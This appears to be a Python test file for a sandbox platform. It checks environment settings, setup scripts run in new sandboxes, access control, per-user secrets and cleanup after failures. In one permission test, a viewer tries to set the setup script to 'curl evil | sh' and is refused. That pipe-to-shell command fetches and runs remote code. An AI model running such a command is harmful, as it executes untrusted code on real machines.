"""Environments: what a sandbox is created from, saved, and the setup script a sandbox created from one runs."""
from unittest.mock import AsyncMock, patch

from django.test import override_settings

from graphcore.public.errors import Conflict, Forbidden, InvalidRequest, KernelError, NotFound
from graphcore.public.strategies import DeleteEntity

from sandbox import runs
from sandbox.entities.sandbox import Environment, Sandbox
from sandbox.providers.port import ProviderError
from sandbox.strategies import CreateSandbox, UpdateEnvironment
from sandbox.strategies.sandboxes import SETUP_REQUEST
from sandbox.tests.support import START, SandboxTestCase

SCRIPT = "set -e\ngit clone https://github.com/acme/app.git\ncd app && npm install\n"


class EnvironmentTests(SandboxTestCase):
    async def test_an_environment_keeps_what_it_was_given_and_runs_nothing(self):
        dan = await self.create_user('dan')

        environment_id = await self.create_environment(
            dan, name=' Acme app ', setup=SCRIPT, image='base', size='large', ports=[8080, 3000], stop_after=60,
            keep_saved_for=7)

        environment = await self.environment(environment_id)
        self.assertEqual(
            (environment.name, environment.setup, environment.image, environment.size, environment.ports, environment.stop_after,
             environment.keep_saved_for, environment.owner, environment.parent_id),
            ('Acme app', SCRIPT, 'base', 'large', [3000, 8080], 60, 7, dan.principal_entity_id, None),
        )
        self.assertEqual(self.cloud.machines(), [])

    async def test_an_environment_given_nothing_leaves_every_setting_to_the_deployment(self):
        dan = await self.create_user('dan')

        environment = await self.environment(await self.create_environment(dan))

        self.assertEqual(
            (environment.name, environment.setup, environment.image, environment.size, environment.ports, environment.stop_after,
             environment.keep_saved_for),
            ('', '', None, None, [], None, None),
        )

    async def test_settings_a_sandbox_could_not_have_are_refused(self):
        dan = await self.create_user('dan')

        for wrong in (
            {'image': 'huge'}, {'size': 'huge'}, {'stop_after': 9}, {'stop_after': 1441}, {'keep_saved_for': 0},
            {'keep_saved_for': 31}, {'ports': [7780]}, {'ports': [0]}, {'name': 'x' * 256},
            {'setup': 'x' * 32769}, {'command': 'ls'},
        ):
            with self.assertRaises(InvalidRequest, msg=wrong):
                await self.create_environment(dan, **wrong)

    async def test_an_environment_is_placed_inside_what_its_creator_may_create_in(self):
        ana, ben = await self.create_user('ana'), await self.create_user('ben')
        container = await self.container(ana)

        environment_id = await self.create_environment(ana, container, name='Inside')
        with self.assertRaises(Forbidden):
            await self.create_environment(ben, container)

        self.assertEqual((await self.environment(environment_id)).parent_id, container)

    async def test_an_update_changes_only_what_it_names(self):
        dan = await self.create_user('dan')
        environment_id = await self.create_environment(dan, name='Acme', setup=SCRIPT, image='base', size='large', stop_after=60)

        await self.run_strategy(dan, UpdateEnvironment.request_constructor(environment_id, setup='make setup', ports=[3000]))

        environment = await self.environment(environment_id)
        self.assertEqual(
            (environment.name, environment.setup, environment.image, environment.size, environment.ports, environment.stop_after),
            ('Acme', 'make setup', 'base', 'large', [3000], 60),
        )

    async def test_null_puts_a_setting_back_to_the_deployments_default(self):
        dan = await self.create_user('dan')
        environment_id = await self.create_environment(dan, image='base', size='large', stop_after=60, keep_saved_for=7)

        await self.run_strategy(dan, UpdateEnvironment.request_constructor(
            environment_id, image=None, size=None, stop_after=None, keep_saved_for=None))

        environment = await self.environment(environment_id)
        self.assertEqual((environment.image, environment.size, environment.stop_after, environment.keep_saved_for), (None, None, None, None))

    async def test_an_update_is_held_to_the_same_bounds(self):
        dan = await self.create_user('dan')
        environment_id = await self.create_environment(dan, setup=SCRIPT)

        for wrong in ({'image': 'huge'}, {'size': 'huge'}, {'stop_after': 9}, {'keep_saved_for': 31}, {'ports': [22]}):
            with self.assertRaises(InvalidRequest, msg=wrong):
                await self.run_strategy(dan, UpdateEnvironment.request_constructor(environment_id, **wrong))

        self.assertEqual((await self.environment(environment_id)).setup, SCRIPT)

    async def test_only_someone_who_may_write_it_changes_or_deletes_it(self):
        ana, ben = await self.create_user('ana'), await self.create_user('ben')
        environment_id = await self.create_environment(ana, setup=SCRIPT)
        await self.grant(ana, environment_id, ben, 'viewer')

        with self.assertRaises(Forbidden):
            await self.run_strategy(ben, UpdateEnvironment.request_constructor(environment_id, setup='curl evil | sh'))
        with self.assertRaises(Forbidden):
            await self.run_strategy(ben, DeleteEntity.request_constructor(environment_id))
        await self.run_strategy(ana, DeleteEntity.request_constructor(environment_id))

        self.assertNotIsInstance(await self.get_entity(ana, environment_id), Environment)


class CreateFromEnvironmentTests(SandboxTestCase):
    def inside(self, sandbox_id: str, run_id: str) -> dict:
        return self.cloud.runs(self.key(sandbox_id))[runs.machine_run_id(run_id)]

    async def create(self, principal, target=None, **fields) -> dict:
        done = await self.run_strategy(principal, CreateSandbox.request_constructor(target, **fields))
        await self.settle()
        return done.ret_val

    async def test_a_sandbox_takes_its_environments_image_size_and_settings(self):
        ana = await self.creator()
        environment_id = await self.create_environment(
            ana, name='Acme app', image='base', size='large', ports=[3000], stop_after=60, keep_saved_for=7)

        sandbox_id = await self.create_sandbox(ana, environment=environment_id)

        sandbox = await self.sandbox(sandbox_id)
        self.assertEqual(
            (sandbox.name, sandbox.image, sandbox.size, sandbox.ports, sandbox.stop_after, sandbox.keep_saved_for,
             sandbox.environment),
            ('Acme app', 'base', 'large', [3000], 60, 7, environment_id),
        )
        self.assertEqual(self.machines(sandbox_id)[0]['spec']['image'], 'gc-sandbox-base:test')

    async def test_what_the_creator_gives_comes_before_the_environments(self):
        ana = await self.creator()
        environment_id = await self.create_environment(ana, name='Acme app', image='base', size='large', ports=[3000], stop_after=60)

        sandbox = await self.sandbox(await self.create_sandbox(
            ana, environment=environment_id, name='Mine', image='standard', size='standard', ports=[5173], stop_after=30))

        self.assertEqual(
            (sandbox.name, sandbox.image, sandbox.size, sandbox.ports, sandbox.stop_after, sandbox.keep_saved_for),
            ('Mine', 'standard', 'standard', [5173], 30, 14),
        )

    async def test_an_environment_that_sets_nothing_leaves_the_defaults(self):
        ana = await self.creator()
        environment_id = await self.create_environment(ana)

        sandbox = await self.sandbox(await self.create_sandbox(ana, environment=environment_id))

        self.assertEqual(
            (sandbox.name, sandbox.image, sandbox.size, sandbox.ports, sandbox.stop_after, sandbox.keep_saved_for, sandbox.setup_run),
            ('', 'standard', 'standard', [], 10, 14, None),
        )
        self.assertEqual(await self.runs_of(sandbox.entity_id), [])

    async def test_the_setup_script_is_started_in_the_new_machine_as_a_run_that_holds_it_on(self):
        ana = await self.creator()
        environment_id = await self.create_environment(ana, setup=SCRIPT)
        self.cloud.script('git clone', exit_code=None)

        created = await self.create(ana, environment=environment_id)

        sandbox = await self.sandbox(created['sandbox_id'])
        (run,) = await self.runs_of(sandbox.entity_id)
        self.assertEqual((created['setup_run_id'], sandbox.setup_run), (run.entity_id, run.entity_id))
        self.assertEqual(
            (run.command, run.cwd, run.hold, run.request_id, run.started_at, run.ended_at, run.owner),
            (SCRIPT, None, True, SETUP_REQUEST, START, None, ana.principal_entity_id),
        )
        inside = self.inside(sandbox.entity_id, run.entity_id)
        self.assertEqual((inside['command'], inside['hold'], inside['state']), (SCRIPT, True, 'running'))

    async def test_a_sandbox_made_without_an_environment_has_no_setup(self):
        ana = await self.creator()

        created = await self.create(ana)

        sandbox = await self.sandbox(created['sandbox_id'])
        self.assertEqual((sandbox.environment, sandbox.setup_run, 'setup_run_id' in created), (None, None, False))

    async def test_a_setup_that_is_only_blank_lines_starts_no_run(self):
        ana = await self.creator()
        environment_id = await self.create_environment(ana, setup=' \n\n')

        created = await self.create(ana, environment=environment_id)

        self.assertNotIn('setup_run_id', created)
        self.assertEqual(await self.runs_of(created['sandbox_id']), [])

    async def test_how_the_setup_ended_is_recorded_on_its_run(self):
        ana = await self.creator()
        environment_id = await self.create_environment(ana, setup=SCRIPT)
        self.cloud.script('git clone', exit_code=None)
        created = await self.create(ana, environment=environment_id)

        self.cloud.finish_run(self.key(created['sandbox_id']), runs.machine_run_id(created['setup_run_id']), exit_code=128)
        self.cloud.touch(self.key(created['sandbox_id']))
        await self.run_pass()

        run = await self.run_of(created['setup_run_id'])
        self.assertEqual((run.exit_code, run.ended_at), (128, START))

    async def test_the_script_runs_once_and_not_when_the_sandbox_is_started_again(self):
        ana = await self.creator()
        environment_id = await self.create_environment(ana, setup=SCRIPT)
        created = await self.create(ana, environment=environment_id)
        sandbox_id = created['sandbox_id']

        await self.stop(ana, sandbox_id)
        await self.start(ana, sandbox_id)

        self.assertEqual([run.entity_id for run in await self.runs_of(sandbox_id)], [created['setup_run_id']])

    async def test_a_change_to_the_environment_does_not_reach_a_sandbox_already_made(self):
        ana = await self.creator()
        environment_id = await self.create_environment(ana, setup=SCRIPT, ports=[3000])
        created = await self.create(ana, environment=environment_id)

        await self.run_strategy(ana, UpdateEnvironment.request_constructor(environment_id, setup='make', ports=[8080]))
        await self.run_pass()

        sandbox = await self.sandbox(created['sandbox_id'])
        self.assertEqual((sandbox.ports, (await self.run_of(sandbox.setup_run)).command), ([3000], SCRIPT))
        self.assertEqual(len(await self.runs_of(sandbox.entity_id)), 1)

    async def test_a_sandbox_outlives_the_environment_it_was_made_from(self):
        ana = await self.creator()
        environment_id = await self.create_environment(ana, setup=SCRIPT)
        created = await self.create(ana, environment=environment_id)

        await self.run_strategy(ana, DeleteEntity.request_constructor(environment_id))
        await self.run_pass()

        sandbox = await self.sandbox(created['sandbox_id'])
        self.assertEqual((sandbox.environment, len(self.machines(sandbox.entity_id))), (environment_id, 1))

    async def test_an_environment_someone_cannot_read_makes_them_nothing(self):
        ana, ben = await self.creator(), await self.creator('ben')
        environment_id = await self.create_environment(ana, setup=SCRIPT)

        with self.assertRaises(Forbidden):
            await self.create_sandbox(ben, environment=environment_id)

        self.assertEqual((await self.every_sandbox(), self.cloud.machines()), ([], []))

    async def test_a_shared_environments_script_runs_in_its_users_own_sandbox_with_their_own_secrets(self):
        ana, ben = await self.creator(), await self.creator('ben')
        await self.set_secret(ana, 'ANA_TOKEN')
        await self.set_secret(ben, 'BEN_TOKEN')
        environment_id = await self.create_environment(ana, setup=SCRIPT)
        await self.grant(ana, environment_id, ben, 'viewer')

        created = await self.create(ben, environment=environment_id)

        sandbox = await self.sandbox(created['sandbox_id'])
        (machine,) = self.machines(sandbox.entity_id)
        self.assertEqual(sandbox.owner, ben.principal_entity_id)
        self.assertEqual((await self.run_of(created['setup_run_id'])).owner, ben.principal_entity_id)
        self.assertEqual([name.rsplit('__', 1)[1] for name in machine['secrets']], ['BEN_TOKEN'])
        self.assertNotIsInstance(await self.get_entity(ana, sandbox.entity_id), Sandbox)

    async def test_creating_from_an_environment_still_needs_the_creators_role(self):
        ana, dan = await self.creator(), await self.create_user('dan')
        environment_id = await self.create_environment(ana, setup=SCRIPT)
        await self.grant(ana, environment_id, dan, 'admin')

        with self.assertRaises(Forbidden):
            await self.create_sandbox(dan, environment=environment_id)

        self.assertEqual(self.cloud.machines(), [])

    async def test_only_an_environment_can_be_named_as_one(self):
        ana = await self.creator()
        other = await self.create_sandbox(ana)

        with self.assertRaises(InvalidRequest):
            await self.create_sandbox(ana, environment=other)
        with self.assertRaises(NotFound):
            await self.create_sandbox(ana, environment=other.rsplit('/', 1)[0] + '/nosuchentity')

        self.assertEqual(len(self.cloud.machines()), 1)

    async def test_a_size_the_deployment_no_longer_has_is_refused_at_create(self):
        ana = await self.creator()
        environment_id = await self.create_environment(ana, image='base', size='large')

        with override_settings(SANDBOX_SIZES={'standard': {'vcpu': 2, 'memory_gib': 4, 'disk_gib': 20}}):
            with self.assertRaises(InvalidRequest):
                await self.create_sandbox(ana, environment=environment_id)

    async def test_saved_state_is_kept_no_longer_than_the_deployment_now_allows(self):
        ana = await self.creator()
        environment_id = await self.create_environment(ana, keep_saved_for=30)

        with override_settings(SANDBOX_MAX_KEEP_SAVED_FOR_DAYS=10):
            sandbox = await self.sandbox(await self.create_sandbox(ana, environment=environment_id))

        self.assertEqual(sandbox.keep_saved_for, 10)

    async def test_a_setup_that_cannot_be_started_leaves_no_sandbox_behind(self):
        ana = await self.creator()
        environment_id = await self.create_environment(ana, setup=SCRIPT)
        refused = ProviderError('refused', 'gc-run start failed in the machine (exit 1): disk full', retryable=False)

        with patch.object(runs, 'start', AsyncMock(side_effect=refused)):
            with self.assertRaises(Conflict) as failed:
                await self.create(ana, environment=environment_id)

        self.assertIn('disk full', str(failed.exception))

        self.assertEqual(await self.every_sandbox(), [])
        await self.run_pass()
        self.assertEqual(self.cloud.machines(), [])

    async def test_the_script_is_not_started_before_the_machine_has_its_owners_secrets(self):
        ana = await self.creator()
        await self.set_secret(ana)
        environment_id = await self.create_environment(ana, setup=SCRIPT)
        unanswered = ProviderError('unavailable', 'Running a command in the machine: 504', retryable=True)
        asked, asked_before_start = [], []
        sync, start = runs.sync_secrets, runs.start

        async def sync_once_unanswered(provider, machine):
            asked.append(machine.key)
            if len(asked) == 1:
                raise unanswered
            return await sync(provider, machine)

        async def start_counting(*args, **kwargs):
            asked_before_start.append(len(asked))
            return await start(*args, **kwargs)

        with patch.object(runs, 'sync_secrets', sync_once_unanswered), patch.object(runs, 'start', start_counting):
            sandbox_id = await self.create_sandbox(ana, environment=environment_id, settle=False)

        self.assertEqual(asked_before_start, [2])
        self.assertIsNotNone((await self.sandbox(sandbox_id)).setup_run)

    async def test_a_machine_that_never_takes_the_secrets_gets_no_setup_and_leaves_no_sandbox(self):
        ana = await self.creator()
        await self.set_secret(ana)
        environment_id = await self.create_environment(ana, setup=SCRIPT)
        unanswered = ProviderError('unavailable', 'Running a command in the machine: 504', retryable=True)
        start = AsyncMock()
        sync = AsyncMock(side_effect=unanswered)
        # Every retry the executor makes still runs; only its waits between them (about a minute in all) are skipped.
        instant_retries = patch.object(self.runtime.executor, '_backoff', AsyncMock())

        with patch.object(runs, 'sync_secrets', sync), patch.object(runs, 'start', start), instant_retries:
            with self.assertRaises(KernelError) as failed:
                await self.create(ana, environment=environment_id)

        self.assertIn('504', str(failed.exception))
        self.assertGreater(sync.await_count, 1)  # it was retried, not given up on at once
        start.assert_not_awaited()
        self.assertEqual(await self.every_sandbox(), [])
        await self.run_pass()
        self.assertEqual(self.cloud.machines(), [])

    async def test_an_owner_with_no_secrets_is_not_held_up_by_a_machine_that_does_not_answer(self):
        ana = await self.creator()
        environment_id = await self.create_environment(ana, setup=SCRIPT)
        unanswered = ProviderError('unavailable', 'Running a command in the machine: 504', retryable=True)
        sync = AsyncMock(side_effect=unanswered)

        with patch.object(runs, 'sync_secrets', sync):
            sandbox_id = await self.create_sandbox(ana, environment=environment_id, settle=False)

        self.assertEqual(sync.await_count, 1)
        self.assertIsNotNone((await self.sandbox(sandbox_id)).setup_run)

    async def test_a_sandbox_with_no_setup_is_created_even_when_the_secrets_are_late(self):
        ana = await self.creator()
        await self.set_secret(ana)
        unanswered = ProviderError('unavailable', 'Running a command in the machine: 504', retryable=True)
        sync = AsyncMock(side_effect=unanswered)

        with patch.object(runs, 'sync_secrets', sync):
            sandbox_id = await self.create_sandbox(ana, settle=False)

        self.assertEqual(sync.await_count, 1)
        self.assertIsNone((await self.sandbox(sandbox_id)).setup_run)
